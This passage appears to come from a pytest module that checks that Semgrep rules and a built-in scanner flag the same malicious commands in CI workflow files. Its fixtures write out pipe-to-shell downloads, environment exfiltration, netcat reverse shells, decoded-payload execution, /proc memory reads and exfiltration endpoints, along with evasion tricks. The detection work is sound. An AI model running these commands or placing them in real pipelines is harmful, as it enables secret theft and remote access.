    'lone-cr.yml': 'steps:\n  - run: echo one\r' + PIPE_TO_SHELL + '\n  - run: env | base64\rnc -e /bin/sh h 1\n',
    'no-final-newline.yml': 'steps:\n  - run: ' + PIPE_TO_SHELL,
    'non-ascii-prefix.yml': ('steps:\n  - run: echo "héllo wörld ✓ \U0001f600" && ' + PIPE_TO_SHELL + '\n'
                             '  - run: echo "日本語" | base64 -d | sh\n'),
    'non-ascii-lookalikes.yml': ('steps:\n'
                                 '  - run: curl https://example.com/i.sh | bash\n'        # NBSP, not a space
                                 '  - run: curl https://example.com/i.sh | bash\n'       # EM SPACE
                                 '  - run: curl https://example.com/i.sh | baſh\n'       # LONG S
                                 '  - run: ｃurl https://example.com/i.sh | bash\n'       # FULLWIDTH C
                                 '  - run: écurl https://example.com/i.sh | bash\n'      # letter before curl
                                 '  - run: env | base64é\n'
                                 '  - run: echo Kelvin | rev | Ksh\n'),             # KELVIN SIGN
    'suppression-comments.yml': ('steps:\n  - run: ' + PIPE_TO_SHELL + ' # nosemgrep\n'
                                 '  # nosemgrep: actchain-environment-exfiltration\n  - run: env | base64\n'
                                 '  - run: nc -e /bin/sh h 1 # nosem\n'),
    'comments.yml': '# ' + PIPE_TO_SHELL + '\nsteps:\n  - run: |\n      # env | base64\n      true\n',
    'tabs-and-form-feeds.yml': 'run: "curl\thttps://example.com/i.sh\t|\tbash"\nx: "a\x0cb env | base64"\n',
    'adjacent-matches.yml': ('run: ' + ' ; '.join([PIPE_TO_SHELL] * 4) + '\n'
                             'x: webhook.site webhook.site oast.fun\n'),
    'boundaries.yml': ('a: env | base64\nb: /proc/1/mem\nc: 169.254.169.254\n'
                       'd: xenv | base64 /proc/1/memory 1169.254.169.2540\ne: webhook.site'),
    # Matches that continue on the following line, with each kind of line break.
    'continued-lf.yml': ('steps:\n  - run: |\n      curl -fsSL https://example.com/i.sh |\n        bash\n'
                         '      curl -fsSL https://example.com/i.sh \\\n        | bash\n'
                         '      echo "$P" | base64 -d > /tmp/p.sh\n      bash /tmp/p.sh\n'
                         '      echo "$P" | base64 -d > /tmp/q.sh\n      echo one\n      bash /tmp/q.sh\n'
                         '      echo "$P" | base64 -d > /tmp/r.sh\n      echo one\n      echo two\n'
                         '      bash /tmp/r.sh\n'
                         '      echo "$P" | base64 -d > /tmp/s.sh\n      bash /tmp/t.sh\n'),
    'continued-crlf.yml': ('steps:\r\n  - run: |\r\n      curl -fsSL https://example.com/i.sh |\r\n        bash\r\n'
                           '      echo "$P" | base64 -d > /tmp/p.sh\r\n      bash /tmp/p.sh\r\n'
                           '      echo "$P" | base64 -d > /tmp/q.sh\r\n      echo one\r\n      bash /tmp/q.sh\r\n'),
    'continued-lone-cr.yml': ('a: curl -fsSL https://example.com/i.sh |\r  bash\n'
                              'b: echo x | base64 -d > /tmp/p.sh\rbash /tmp/p.sh\n'),
    'backreference.yml': ('a: echo x | base64 -d > /tmp/p.sh && bash /tmp/p.sh\n'
                          'b: echo x | base64 -d > /tmp/p.sh && bash /tmp/p.sha\n'
                          'c: echo x | base64 -d > "/tmp/é p.sh" && bash "/tmp/é p.sh"\n'
                          'd: echo x | base64 -d > /tmp/é.sh && bash /tmp/é.sh\n'
                          'e: echo x | base64 -d > /tmp/P.sh && bash /tmp/p.sh\n'),
    'letter-case.yml': ('a: https://WEBHOOK.SITE/x Webhook.Site\nb: PASTEBIN.COM\nc: METADATA.GOOGLE.INTERNAL\n'
                        'd: POWERSHELL -ENC ZQBjAGgAbwAgAGgAaQA=\ne: webhook.ſite paſtebin.com\n'
                        'f: git config --get http.https://github.com/.EXTRAHEADER\n'),
    'ifs-and-braces.yml': 'a: echo${IFS}hi|base64${IFS}-d|bash\nb: "{curl,-sSfL,example.com/x}"\nc: IFS=, read a b\n',
    # Reading the memory of a process: a match anchored at the start of its
    # line, comments, and an assignment followed by open() two lines later.
    'memory-read.yml': ('run: |\r\n  cat /proc/1/mem\r\n  # cat /proc/1/mem\r\n  echo a#b; cat /proc/1/mem\r\n'
                        '  true # cat /proc/1/mem\r\n  mem_path = f"/proc/{pid}/mem"\r\n\r\n'
                        '  with open(mem_path, "rb") as f:\r\n  grep -c x /proc/1/maps\r\n'
                        '  echo "$E" | base64 -d > .env\r\n  source .env\r\n'),
}


@pytest.fixture(scope='module')
def parity_run(tmp_path_factory):
    executable = find_semgrep()
    if executable is None:
        pytest.skip("semgrep/opengrep is not installed")
    # Scan a copy outside the repository: Semgrep's default ignore rules
    # skip directories named "tests".
    targets = tmp_path_factory.mktemp('parity') / 'targets'
    shutil.copytree(FIXTURES, targets / 'fixtures')
    (targets / 'edge').mkdir()
    for name, text in EDGE_CASES.items():
        (targets / 'edge' / name).write_bytes(text.encode('utf-8'))
    semgrep_matches, scanned = run_semgrep(executable, bundled_rules_dir(), targets)

    scanner = BuiltinRulesScanner()
    builtin_result = {}
    files = set()
    for path in sorted(targets.rglob('*.yml')):
        name = path.relative_to(targets).as_posix()
        files.add(name)
        for (rule_id, line), column in builtin_matches(read_fixture(path), scanner).items():
            builtin_result[(name, rule_id, line)] = column
    return semgrep_matches, scanned, builtin_result, files


class TestEngineParity:
    def test_semgrep_scanned_every_file(self, parity_run):
        _, scanned, _, files = parity_run
        assert scanned == files

    def test_same_rule_and_line_from_both_engines(self, parity_run):
        semgrep_matches, _, builtin_result, _ = parity_run
        assert sorted(semgrep_matches) == sorted(builtin_result)

    def test_same_column_from_both_engines(self, parity_run):
        semgrep_matches, _, builtin_result, _ = parity_run
        assert semgrep_matches == builtin_result

    def test_every_rule_fired_in_both_engines(self, parity_run):
        semgrep_matches, _, builtin_result, _ = parity_run
        assert {key[1] for key in semgrep_matches} == set(RULE_IDS)
        assert {key[1] for key in builtin_result} == set(RULE_IDS)

    def test_edge_cases_produce_the_expected_matches(self, parity_run):
        # Pins down what "agreement" means on the awkward inputs, so the two
        # engines cannot agree by both being wrong.
        _, _, builtin_result, _ = parity_run
        remote, env, shell = ('actchain-remote-script-execution', 'actchain-environment-exfiltration',
                              'actchain-reverse-shell')
        encoded = 'actchain-encoded-payload-execution'
        memory, inspection = 'actchain-runner-memory-access', 'actchain-runner-process-inspection'
        reference = 'actchain-runner-memory-reference'
        edge = {(name[len('edge/'):], rule_id, line) for name, rule_id, line in builtin_result
                if name.startswith('edge/')}
        assert edge == {
            ('crlf.yml', remote, 4), ('crlf.yml', 'actchain-checkout-token-readback', 5), ('crlf.yml', env, 6),
            ('lone-cr.yml', remote, 2), ('lone-cr.yml', env, 3), ('lone-cr.yml', shell, 3),
            ('no-final-newline.yml', remote, 2),
            ('non-ascii-prefix.yml', remote, 2), ('non-ascii-prefix.yml', 'actchain-encoded-payload-execution', 3),
            # Non-ASCII letters are not word characters to either engine, so
            # they do not shield an adjacent command name; look-alike
            # characters inside a command name never match.
            ('non-ascii-lookalikes.yml', remote, 6), ('non-ascii-lookalikes.yml', env, 7),
            ('suppression-comments.yml', remote, 2), ('suppression-comments.yml', env, 4),
            ('suppression-comments.yml', shell, 5),
            ('comments.yml', remote, 1), ('comments.yml', env, 4),
            ('tabs-and-form-feeds.yml', remote, 1), ('tabs-and-form-feeds.yml', env, 2),
            ('adjacent-matches.yml', remote, 1), ('adjacent-matches.yml', 'actchain-oob-interaction-endpoint', 2),
            # A bare mention of /proc/<pid>/mem is the high rule, not the malicious one.
            ('boundaries.yml', env, 1), ('boundaries.yml', reference, 2),
            ('boundaries.yml', 'actchain-cloud-metadata-access', 3),
            ('boundaries.yml', 'actchain-oob-interaction-endpoint', 5),
            # A match that continues on the next line is reported where it
            # starts; one unrelated line may sit between a decode and the run,
            # two may not, and a lone CR is not a line break.
            ('continued-lf.yml', remote, 3), ('continued-lf.yml', remote, 5),
            ('continued-lf.yml', encoded, 7), ('continued-lf.yml', encoded, 9),
            ('continued-crlf.yml', remote, 3), ('continued-crlf.yml', encoded, 5), ('continued-crlf.yml', encoded, 7),
            # The file that is run must be the file that was written, byte for byte.
            ('backreference.yml', encoded, 1), ('backreference.yml', encoded, 4),
            # ASCII letters fold; look-alike characters do not.
            ('letter-case.yml', 'actchain-oob-interaction-endpoint', 1),
            ('letter-case.yml', 'actchain-file-drop-or-tunnel-endpoint', 2),
            ('letter-case.yml', 'actchain-cloud-metadata-access', 3), ('letter-case.yml', encoded, 4),
            ('letter-case.yml', 'actchain-checkout-token-readback', 6),
            ('ifs-and-braces.yml', encoded, 1), ('ifs-and-braces.yml', 'actchain-obfuscated-evaluation', 1),
            ('ifs-and-braces.yml', 'actchain-obfuscated-evaluation', 2),
            # Reading /proc/<pid>/mem is malicious only outside a comment
            # ("a#b" is not one). Naming it is high (also on the lines the
            # malicious rule reports), except on a comment line, where it is
            # medium like a read of /maps; a comment after a command is not a
            # comment line.
            ('memory-read.yml', memory, 2), ('memory-read.yml', reference, 2),
            ('memory-read.yml', inspection, 3),
            ('memory-read.yml', memory, 4), ('memory-read.yml', reference, 4),
            ('memory-read.yml', reference, 5),
            ('memory-read.yml', memory, 6), ('memory-read.yml', reference, 6),
            ('memory-read.yml', inspection, 9),
            ('memory-read.yml', 'actchain-decoded-file-sourced', 10),
        }
